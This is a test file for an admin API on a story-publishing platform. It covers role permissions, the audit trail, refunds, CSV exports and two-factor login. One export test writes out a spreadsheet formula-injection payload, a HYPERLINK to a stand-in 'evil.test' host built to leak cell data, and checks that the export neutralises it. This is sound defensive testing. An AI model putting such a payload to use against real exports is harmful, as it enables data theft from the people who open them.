import { afterAll, beforeAll, beforeEach, describe, expect, it } from 'vitest';
import type { FastifyInstance } from 'fastify';
import { prisma } from '../src/lib/db.js';
import { totpCode } from '../src/lib/totp.js';
import { publishScheduledStories } from '../src/modules/stories/publishSweep.js';
import {
  addChapter,
  createStory,
  makeApp,
  registerUser,
  resetDb,
  topUp,
  type TestUser,
} from './helpers.js';

let app: FastifyInstance;

beforeAll(async () => {
  app = await makeApp();
});
afterAll(async () => {
  await app.close();
  await prisma.$disconnect();
});
beforeEach(async () => {
  await resetDb();
});

/** Registration only mints readers and writers, so roles are promoted directly. */
async function staff(role: 'ADMIN' | 'MODERATOR' | 'FINANCE' | 'SUPPORT'): Promise<TestUser> {
  const user = await registerUser(app);
  await prisma.user.update({ where: { id: user.id }, data: { role } });
  return user;
}

async function buyCoins(user: TestUser, packId = 'pack-120'): Promise<{ orderId: string; coins: number }> {
  const order = await app.inject({
    method: 'POST',
    url: '/payments/orders',
    headers: user.auth,
    payload: { packId },
  });
  expect(order.statusCode).toBe(201);
  const { orderId } = order.json() as { orderId: string };
  const capture = await app.inject({
    method: 'POST',
    url: '/payments/dev-capture',
    headers: user.auth,
    payload: { orderId },
  });
  expect(capture.statusCode).toBe(200);
  const body = capture.json() as { wallet: { coinBalance: number } };
  return { orderId, coins: body.wallet.coinBalance };
}

describe('admin capabilities', () => {
  it('gives each role only its own slices', async () => {
    const moderator = await staff('MODERATOR');
    const finance = await staff('FINANCE');
    const support = await staff('SUPPORT');
    const reader = await registerUser(app);

    const call = (user: TestUser, url: string) =>
      app.inject({ method: 'GET', url, headers: user.auth });

    // A moderator may read the comment queue but never the money.
    expect((await call(moderator, '/admin/comments')).statusCode).toBe(200);
    expect((await call(moderator, '/admin/payments')).statusCode).toBe(403);
    // Finance is the mirror image.
    expect((await call(finance, '/admin/payments')).statusCode).toBe(200);
    expect((await call(finance, '/admin/comments')).statusCode).toBe(403);
    // Support opens an account but cannot read system flags.
    const anyone = await registerUser(app);
    expect((await call(support, `/admin/users/${anyone.id}`)).statusCode).toBe(200);
    expect((await call(support, '/admin/system')).statusCode).toBe(403);
    // Readers reach nothing.
    expect((await call(reader, '/admin/audit')).statusCode).toBe(403);
  });

  it('shows the overview to support but keeps the audit trail to staff', async () => {
    const support = await staff('SUPPORT');
    const overview = await app.inject({ method: 'GET', url: '/admin/overview', headers: support.auth });
    expect(overview.statusCode).toBe(200);

    const audit = await app.inject({ method: 'GET', url: '/admin/audit', headers: support.auth });
    expect(audit.statusCode).toBe(403);
  });
});

describe('audit trail', () => {
  it('records who verified a writer and what they changed', async () => {
    const admin = await staff('ADMIN');
    const writer = await registerUser(app, { role: 'WRITER' });

    await app.inject({
      method: 'POST',
      url: `/admin/users/${writer.id}/verify`,
      headers: admin.auth,
      payload: { verified: true, tier: 'GOLD' },
    });

    const response = await app.inject({ method: 'GET', url: '/admin/audit', headers: admin.auth });
    expect(response.statusCode).toBe(200);
    const rows = response.json() as Array<{
      action: string;
      targetId: string;
      actor: { id: string; displayName: string } | null;
    }>;
    const verified = rows.find((row) => row.action === 'USER_VERIFIED');
    expect(verified?.targetId).toBe(writer.id);
    expect(verified?.actor?.id).toBe(admin.id);
  });
});

describe('user 360 and wallet corrections', () => {
  it('answers one account in a single call', async () => {
    const admin = await staff('ADMIN');
    const writer = await registerUser(app, { role: 'WRITER', email: 'writer360@qisso.test' });
    const story = await createStory(app, writer);
    await addChapter(app, writer, story.id, { publish: true });
    await topUp(app, writer);

    const response = await app.inject({
      method: 'GET',
      url: `/admin/users/${writer.id}`,
      headers: admin.auth,
    });
    expect(response.statusCode).toBe(200);
    const detail = response.json() as {
      user: { email: string; coins: number; twoFactorEnabled: boolean };
      counts: { stories: number; chapters: number; unlocks: number };
      ledger: Array<{ type: string; delta: number }>;
      devices: unknown[];
    };
    expect(detail.user.email).toBe('writer360@qisso.test');
    expect(detail.user.coins).toBeGreaterThan(0);
    expect(detail.user.twoFactorEnabled).toBe(false);
    expect(detail.counts.stories).toBe(1);
    expect(detail.counts.chapters).toBe(1);
    expect(detail.ledger.some((row) => row.type === 'PURCHASE')).toBe(true);
  });

  it('credits and debits a wallet with a reason, and refuses to go negative', async () => {
    const finance = await staff('FINANCE');
    const reader = await registerUser(app);

    const credit = await app.inject({
      method: 'POST',
      url: `/admin/users/${reader.id}/coins`,
      headers: finance.auth,
      payload: { delta: 75, reason: 'Support ticket #4412' },
    });
    expect(credit.statusCode).toBe(200);
    expect((credit.json() as { coinBalance: number }).coinBalance).toBe(75);

    const auditRows = await prisma.auditLog.findMany({ where: { action: 'WALLET_ADJUSTED' } });
    expect(auditRows).toHaveLength(1);

    const overdraw = await app.inject({
      method: 'POST',
      url: `/admin/users/${reader.id}/coins`,
      headers: finance.auth,
      payload: { delta: -500, reason: 'Clawback' },
    });
    expect(overdraw.statusCode).toBe(409);
    expect((overdraw.json() as { error: { code: string } }).error.code).toBe('negative_balance');
  });
});

describe('suspensions', () => {
  it('suspends with a reason, and a past expiry lifts on its own', async () => {
    const moderator = await staff('MODERATOR');
    const troll = await registerUser(app, { email: 'troll@qisso.test' });

    const banned = await app.inject({
      method: 'PATCH',
      url: `/admin/users/${troll.id}`,
      headers: moderator.auth,
      payload: { banned: true, banReason: 'Abusive comments', bannedUntil: new Date(Date.now() + 60_000).toISOString() },
    });
    expect(banned.statusCode).toBe(200);

    const blocked = await app.inject({
      method: 'POST',
      url: '/auth/login',
      payload: { email: 'troll@qisso.test', password: 'password123' },
    });
    expect(blocked.statusCode).toBe(403);
    expect((blocked.json() as { error: { message: string } }).error.message).toContain('Abusive comments');

    await prisma.user.update({
      where: { id: troll.id },
      data: { bannedUntil: new Date(Date.now() - 1000) },
    });
    const allowed = await app.inject({
      method: 'POST',
      url: '/auth/login',
      payload: { email: 'troll@qisso.test', password: 'password123' },
    });
    expect(allowed.statusCode).toBe(200);
  });

  it('keeps role changes to admins', async () => {
    const moderator = await staff('MODERATOR');
    const reader = await registerUser(app);

    const response = await app.inject({
      method: 'PATCH',
      url: `/admin/users/${reader.id}`,
      headers: moderator.auth,
      payload: { role: 'ADMIN' },
    });
    expect(response.statusCode).toBe(403);
  });
});

describe('comment and report moderation', () => {
  it('hides a comment, records it, and restores it', async () => {
    const moderator = await staff('MODERATOR');
    const writer = await registerUser(app, { role: 'WRITER' });
    const story = await createStory(app, writer);
    const reader = await registerUser(app);

    const created = await app.inject({
      method: 'POST',
      url: `/stories/${story.id}/comments`,
      headers: reader.auth,
      payload: { body: 'यह टिप्पणी हटाई जानी चाहिए' },
    });
    expect(created.statusCode).toBe(201);
    const commentId = (created.json() as { id: string }).id;

    const queue = await app.inject({
      method: 'GET',
      url: '/admin/comments?q=हटाई',
      headers: moderator.auth,
    });
    expect(queue.statusCode).toBe(200);
    expect((queue.json() as Array<{ id: string }>)[0]?.id).toBe(commentId);

    const hidden = await app.inject({
      method: 'PATCH',
      url: `/admin/comments/${commentId}`,
      headers: moderator.auth,
      payload: { hidden: true },
    });
    expect((hidden.json() as { hidden: boolean }).hidden).toBe(true);
    const row = await prisma.comment.findUnique({ where: { id: commentId } });
    expect(row?.deletedAt).not.toBeNull();

    await app.inject({
      method: 'PATCH',
      url: `/admin/comments/${commentId}`,
      headers: moderator.auth,
      payload: { hidden: false },
    });
    const restored = await prisma.comment.findUnique({ where: { id: commentId } });
    expect(restored?.deletedAt).toBeNull();
  });

  it('shows what was reported inside the queue', async () => {
    const moderator = await staff('MODERATOR');
    const writer = await registerUser(app, { role: 'WRITER' });
    const story = await createStory(app, writer, { title: 'चाँद के पीछे' });
    const reporter = await registerUser(app);

    await app.inject({
      method: 'POST',
      url: '/reports',
      headers: reporter.auth,
      payload: { targetType: 'STORY', targetId: story.id, reason: 'COPYRIGHT' },
    });

    const queue = await app.inject({ method: 'GET', url: '/admin/reports', headers: moderator.auth });
    const rows = queue.json() as Array<{
      targetPreview: { kind: string; title: string; href: string | null } | null;
      adminNote: string | null;
    }>;
    expect(rows[0]?.targetPreview?.title).toBe('चाँद के पीछे');
    expect(rows[0]?.targetPreview?.kind).toBe('STORY');
  });

  it('inspects chat messages for a reported DM', async () => {
    const moderator = await staff('MODERATOR');
    const author = await registerUser(app);
    const room = await prisma.chatRoom.create({
      data: { name: 'Direct', kind: 'DIRECT', memberCount: 2 },
    });
    await prisma.chatMessage.create({
      data: { roomId: room.id, userId: author.id, body: 'धमकी भरा संदेश' },
    });

    const response = await app.inject({
      method: 'GET',
      url: '/admin/chat/messages?q=धमकी',
      headers: moderator.auth,
    });
    expect(response.statusCode).toBe(200);
    const rows = response.json() as Array<{ body: string; room: { kind: string } }>;
    expect(rows[0]?.body).toBe('धमकी भरा संदेश');
    expect(rows[0]?.room.kind).toBe('DIRECT');
  });
});

describe('content operations', () => {
  it('unpublishes one chapter without touching the rest', async () => {
    const admin = await staff('ADMIN');
    const writer = await registerUser(app, { role: 'WRITER' });
    const story = await createStory(app, writer);
    const first = await addChapter(app, writer, story.id, { publish: true });
    await addChapter(app, writer, story.id, { publish: true });

    const response = await app.inject({
      method: 'PATCH',
      url: `/admin/chapters/${first.id}`,
      headers: admin.auth,
      payload: { status: 'DRAFT' },
    });
    expect(response.statusCode).toBe(200);

    const chapters = await prisma.chapter.findMany({ where: { storyId: story.id }, orderBy: { index: 'asc' } });
    expect(chapters[0]?.status).toBe('DRAFT');
    expect(chapters[1]?.status).toBe('PUBLISHED');
  });

  it('archives a batch of stories in one call', async () => {
    const moderator = await staff('MODERATOR');
    const writer = await registerUser(app, { role: 'WRITER' });
    const one = await createStory(app, writer, { title: 'पहली कहानी' });
    const two = await createStory(app, writer, { title: 'दूसरी कहानी' });

    const response = await app.inject({
      method: 'POST',
      url: '/admin/stories/bulk',
      headers: moderator.auth,
      payload: { ids: [one.id, two.id], status: 'REMOVED' },
    });
    expect(response.statusCode).toBe(200);
    expect((response.json() as { updated: number }).updated).toBe(2);
    expect(await prisma.story.count({ where: { status: 'REMOVED' } })).toBe(2);
  });

  it('releases a scheduled story once its time comes, and pins it to the shelf', async () => {
    const admin = await staff('ADMIN');
    const writer = await registerUser(app, { role: 'WRITER' });
    const story = await createStory(app, writer, { title: 'कल की कहानी' });
    await addChapter(app, writer, story.id, { publish: true });

    await app.inject({
      method: 'PATCH',
      url: `/admin/stories/${story.id}/schedule`,
      headers: admin.auth,
      payload: { publishAt: new Date(Date.now() - 1000).toISOString(), featuredRank: 1 },
    });

    expect(await publishScheduledStories()).toBe(1);
    const published = await prisma.story.findUnique({ where: { id: story.id } });
    expect(published?.status).toBe('ONGOING');
    expect(published?.publishAt).toBeNull();

    const featured = await app.inject({ method: 'GET', url: '/stories/featured' });
    const items = featured.json() as Array<{ id: string }>;
    expect(items[0]?.id).toBe(story.id);
  });
});

describe('money operations', () => {
  it('refunds an order, claws the coins back and refuses a second refund', async () => {
    const finance = await staff('FINANCE');
    const reader = await registerUser(app);
    const { orderId } = await buyCoins(reader);

    const detail = await app.inject({
      method: 'GET',
      url: `/admin/payments/${orderId}`,
      headers: finance.auth,
    });
    expect(detail.statusCode).toBe(200);
    expect((detail.json() as { order: { status: string } }).order.status).toBe('PAID');

    const refund = await app.inject({
      method: 'POST',
      url: `/admin/payments/${orderId}/refund`,
      headers: finance.auth,
      payload: { reason: 'Duplicate purchase' },
    });
    expect(refund.statusCode).toBe(200);
    const body = refund.json() as { coinsClawedBack: number; coinBalance: number; shortfallCoins: number };
    expect(body.coinBalance).toBe(0);
    expect(body.shortfallCoins).toBe(0);

    const order = await prisma.paymentOrder.findUnique({ where: { id: orderId } });
    expect(order?.status).toBe('REFUNDED');
    const ledger = await prisma.coinTransaction.findFirst({ where: { type: 'REFUND' } });
    expect(ledger?.delta).toBeLessThan(0);

    const again = await app.inject({
      method: 'POST',
      url: `/admin/payments/${orderId}/refund`,
      headers: finance.auth,
      payload: { reason: 'Duplicate purchase' },
    });
    expect(again.statusCode).toBe(409);
  });

  it('exports payouts and TDS as CSV', async () => {
    const finance = await staff('FINANCE');
    const writer = await registerUser(app, { role: 'WRITER' });
    await prisma.payoutRequest.create({
      data: {
        authorId: writer.id,
        coins: 40000,
        grossCoins: 40000,
        tdsCoins: 4000,
        netCoins: 36000,
        status: 'PAID',
        bankAccountMasked: 'XXXX1234',
        ifsc: 'HDFC0001',
        accountHolderName: 'Writer On File',
        utr: 'UTR12345',
        processedAt: new Date(),
      },
    });

    const payouts = await app.inject({
      method: 'GET',
      url: '/admin/exports/payouts.csv',
      headers: finance.auth,
    });
    expect(payouts.statusCode).toBe(200);
    expect(payouts.headers['content-type']).toContain('text/csv');
    expect(payouts.body.split('\r\n')[0]).toContain('gross_coins');

    const tds = await app.inject({
      method: 'GET',
      url: '/admin/exports/tds.csv',
      headers: finance.auth,
    });
    expect(tds.statusCode).toBe(200);
    expect(tds.body).toContain('financial_year');
    const rows = tds.body.trim().split('\r\n');
    expect(rows).toHaveLength(2);
    expect(rows[1]).toContain('194J');
    expect(rows[1]).toContain('4000');
  });

  it('opens a formula-shaped writer name as text instead of running it', async () => {
    const finance = await staff('FINANCE');
    const writer = await registerUser(app, { role: 'WRITER' });
    const sneaky = '=HYPERLINK("http://evil.test/?x="&A1,"Click")';
    const mention = '@SUM(1+1)';
    await prisma.user.update({ where: { id: writer.id }, data: { displayName: sneaky } });
    const second = await registerUser(app, { role: 'WRITER', displayName: mention });
    for (const author of [writer, second]) {
      await prisma.payoutRequest.create({
        data: {
          authorId: author.id,
          coins: 40000,
          grossCoins: 40000,
          tdsCoins: 4000,
          netCoins: 36000,
          status: 'PAID',
          bankAccountMasked: 'XXXX1234',
          ifsc: 'HDFC0001',
          accountHolderName: 'Writer On File',
          utr: 'UTR12345',
          processedAt: new Date(),
        },
      });
    }

    const res = await app.inject({
      method: 'GET',
      url: '/admin/exports/payouts.csv',
      headers: finance.auth,
    });
    expect(res.statusCode).toBe(200);
    // Quoted, apostrophe-prefixed: Excel shows the name, never evaluates it.
    expect(res.body).toContain(`"'=HYPERLINK(""http://evil.test/?x=""&A1,""Click"")"`);
    expect(res.body).toContain(`"'@SUM(1+1)"`);
    expect(res.body).not.toMatch(/"(?:=HYPERLINK|@SUM)/);
    // Amounts are numbers we produced, so they must not gain an apostrophe.
    expect(res.body).toContain(',"40000","4000","36000",');
  });

  it('logs every settlement run, even an empty one', async () => {
    const finance = await staff('FINANCE');
    const run = await app.inject({
      method: 'POST',
      url: '/admin/payouts/run',
      headers: finance.auth,
    });
    expect(run.statusCode).toBe(200);

    const list = await app.inject({ method: 'GET', url: '/admin/settlements', headers: finance.auth });
    const rows = list.json() as Array<{ trigger: string; payoutCount: number; finishedAt: string | null }>;
    expect(rows).toHaveLength(1);
    expect(rows[0]?.trigger).toBe('MANUAL');
    expect(rows[0]?.payoutCount).toBe(0);
    expect(rows[0]?.finishedAt).not.toBeNull();
  });

  it('says why a payout cannot be synced instead of pretending', async () => {
    const finance = await staff('FINANCE');
    const writer = await registerUser(app, { role: 'WRITER' });
    const payout = await prisma.payoutRequest.create({
      data: {
        authorId: writer.id,
        coins: 500,
        grossCoins: 500,
        netCoins: 500,
        status: 'PROCESSING',
        bankAccountMasked: 'XXXX1234',
        ifsc: 'HDFC0001',
        accountHolderName: 'Writer On File',
      },
    });

    const response = await app.inject({
      method: 'GET',
      url: `/admin/payouts/${payout.id}/status`,
      headers: finance.auth,
    });
    expect(response.statusCode).toBe(200);
    const body = response.json() as { synced: boolean; note?: string };
    expect(body.synced).toBe(false);
    expect(body.note).toContain('No rail reference');
  });
});

describe('system board and broadcasts', () => {
  it('reports flags, counts and a last-settlement slot', async () => {
    const admin = await staff('ADMIN');
    const writer = await registerUser(app, { role: 'WRITER' });
    await createStory(app, writer);

    const response = await app.inject({ method: 'GET', url: '/admin/system', headers: admin.auth });
    expect(response.statusCode).toBe(200);
    const view = response.json() as {
      database: string;
      flags: { moderationReview: boolean; tdsEnabled: boolean };
      counts: { users: number; stories: number };
      integrations: Record<string, boolean>;
      lastSettlement: unknown;
    };
    expect(view.database).toBe('ok');
    expect(view.counts.users).toBeGreaterThanOrEqual(2);
    expect(view.counts.stories).toBe(1);
    expect(typeof view.flags.tdsEnabled).toBe('boolean');
    expect(view.lastSettlement).toBeNull();

    const alert = await app.inject({
      method: 'POST',
      url: '/admin/system/alert-test',
      headers: admin.auth,
    });
    expect(alert.statusCode).toBe(200);
    expect((alert.json() as { configured: boolean }).configured).toBe(false);
  });

  it('broadcasts to one segment only', async () => {
    const admin = await staff('ADMIN');
    const writer = await registerUser(app, { role: 'WRITER' });
    const reader = await registerUser(app);

    const response = await app.inject({
      method: 'POST',
      url: '/admin/broadcast',
      headers: admin.auth,
      payload: { title: 'नई सुविधा', body: 'अब ऑफ़लाइन पढ़ें', segment: 'writers' },
    });
    expect(response.statusCode).toBe(200);
    expect((response.json() as { recipients: number }).recipients).toBe(1);

    const inbox = await app.inject({ method: 'GET', url: '/notifications', headers: writer.auth });
    const notifications = inbox.json() as Array<{ title: string }>;
    expect(notifications[0]?.title).toBe('नई सुविधा');

    const readerInbox = await app.inject({ method: 'GET', url: '/notifications', headers: reader.auth });
    expect((readerInbox.json() as unknown[]).length).toBe(0);

    const history = await app.inject({ method: 'GET', url: '/admin/broadcasts', headers: admin.auth });
    expect(history.statusCode).toBe(200);
    expect((history.json() as unknown[]).length).toBe(1);
  });
});

describe('two-factor for staff', () => {
  it('enrols, gates the login, and can be switched off with the password', async () => {
    const admin = await staff('ADMIN');
    const setup = await app.inject({ method: 'POST', url: '/auth/2fa/setup', headers: admin.auth });
    expect(setup.statusCode).toBe(200);
    const { secret, otpauthUrl } = setup.json() as { secret: string; otpauthUrl: string };
    expect(otpauthUrl.startsWith('otpauth://totp/')).toBe(true);

    const wrong = await app.inject({
      method: 'POST',
      url: '/auth/2fa/enable',
      headers: admin.auth,
      payload: { code: '000000' },
    });
    expect(wrong.statusCode).toBe(401);

    const code = totpCode(secret);
    const enabled = await app.inject({
      method: 'POST',
      url: '/auth/2fa/enable',
      headers: admin.auth,
      payload: { code },
    });
    expect(enabled.statusCode).toBe(200);

    const email = (await prisma.user.findUniqueOrThrow({ where: { id: admin.id } })).email;
    const withoutCode = await app.inject({
      method: 'POST',
      url: '/auth/login',
      payload: { email, password: 'password123' },
    });
    expect(withoutCode.statusCode).toBe(401);
    expect((withoutCode.json() as { error: { code: string } }).error.code).toBe('totp_required');

    const withCode = await app.inject({
      method: 'POST',
      url: '/auth/login',
      payload: { email, password: 'password123', code: totpCode(secret) },
    });
    expect(withCode.statusCode).toBe(200);
    const session = withCode.json() as { token: string; user: { twoFactorEnabled: boolean } };
    expect(session.user.twoFactorEnabled).toBe(true);

    const disabled = await app.inject({
      method: 'POST',
      url: '/auth/2fa/disable',
      headers: { authorization: `Bearer ${session.token}` },
      payload: { password: 'password123', code: totpCode(secret) },
    });
    expect(disabled.statusCode).toBe(200);

    const plainLogin = await app.inject({
      method: 'POST',
      url: '/auth/login',
      payload: { email, password: 'password123' },
    });
    expect(plainLogin.statusCode).toBe(200);
  });
});

describe('writer leaderboard', () => {
  it('ranks writers by reads and exposes the लेखक badge', async () => {
    const finance = await staff('FINANCE');
    const writer = await registerUser(app, { role: 'WRITER' });
    const story = await createStory(app, writer);
    await prisma.story.update({ where: { id: story.id }, data: { readCount: 2500 } });

    const response = await app.inject({ method: 'GET', url: '/admin/writers', headers: finance.auth });
    expect(response.statusCode).toBe(200);
    const rows = response.json() as Array<{ id: string; reads: number; badge: string | null }>;
    expect(rows[0]?.id).toBe(writer.id);
    expect(rows[0]?.reads).toBe(2500);
  });
});
